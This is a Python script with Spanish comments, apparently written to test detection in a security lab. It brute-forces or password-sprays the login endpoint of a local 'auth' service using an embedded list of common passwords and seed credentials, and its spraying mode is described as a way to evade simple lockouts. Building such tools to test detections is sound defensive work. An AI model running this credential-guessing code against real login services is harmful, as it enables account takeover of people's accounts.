"""Fuerza bruta / password spraying contra el login del servicio auth.

Genera eventos `auth.login.fail` masivos: el patrón que una detección de
brute force debería levantar. En modo hardened verás el lockout (HTTP 429).

Uso:
  python brute_force.py --user admin                    # fuerza bruta sobre un usuario
  python brute_force.py --spray                         # 1 password frecuente x N usuarios
  python brute_force.py --url http://localhost:8001/login --user admin --delay 0.2
"""
import argparse
import json
import sys
import time
import urllib.error
import urllib.request

# Wordlist embebida (passwords frecuentes + credenciales semilla del lab)
WORDLIST = [
    "password", "123456", "qwerty", "letmein", "admin", "admin123", "password1",
    "iloveyou", "welcome", "monkey", "dragon", "master", "alice123", "bob123",
    "changeme", "secret", "secret123", "P@ssw0rd", "12345678", "abc123",
]
USERS = ["admin", "alice", "bob", "root", "test", "guest"]


def try_login(url: str, username: str, password: str) -> tuple[int, str]:
    req = urllib.request.Request(
        url,
        data=json.dumps({"username": username, "password": password}).encode(),
        headers={"Content-Type": "application/json"},
        method="POST",
    )
    try:
        with urllib.request.urlopen(req, timeout=5) as resp:
            return resp.status, resp.read().decode()
    except urllib.error.HTTPError as exc:
        return exc.code, exc.read().decode(errors="replace")[:200]
    except urllib.error.URLError as exc:
        return -1, str(exc)


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    parser.add_argument("--url", default="http://auth:8001/login", help="endpoint de login")
    parser.add_argument("--user", default="admin", help="usuario objetivo (modo fuerza bruta)")
    parser.add_argument("--spray", action="store_true", help="spraying: pocas passwords x muchos usuarios")
    parser.add_argument("--delay", type=float, default=0.0, help="pausa entre intentos (segundos)")
    args = parser.parse_args()

    found: list[tuple[str, str]] = []
    attempts = 0

    if args.spray:
        # Password spraying: evade lockouts simples distribuyendo entre cuentas
        combos = [(u, p) for p in ["admin123", "password", "123456", "alice123", "bob123"] for u in USERS]
    else:
        combos = [(args.user, p) for p in WORDLIST]

    print(f"[*] Objetivo: {args.url} — {len(combos)} intentos")
    for username, password in combos:
        attempts += 1
        status, body = try_login(args.url, username, password)
        if status == 200:
            print(f"[+] CREDENCIAL VÁLIDA: {username}:{password}")
            found.append((username, password))
        elif status == 429:
            print(f"[!] lockout detectado (HTTP 429) tras {attempts} intentos — la defensa funciona")
            break
        else:
            print(f"    {username}:{password} -> HTTP {status}")
        time.sleep(args.delay)

    print(f"\n[+] {attempts} intentos, {len(found)} credenciales válidas")
    return 0


if __name__ == "__main__":
    sys.exit(main())
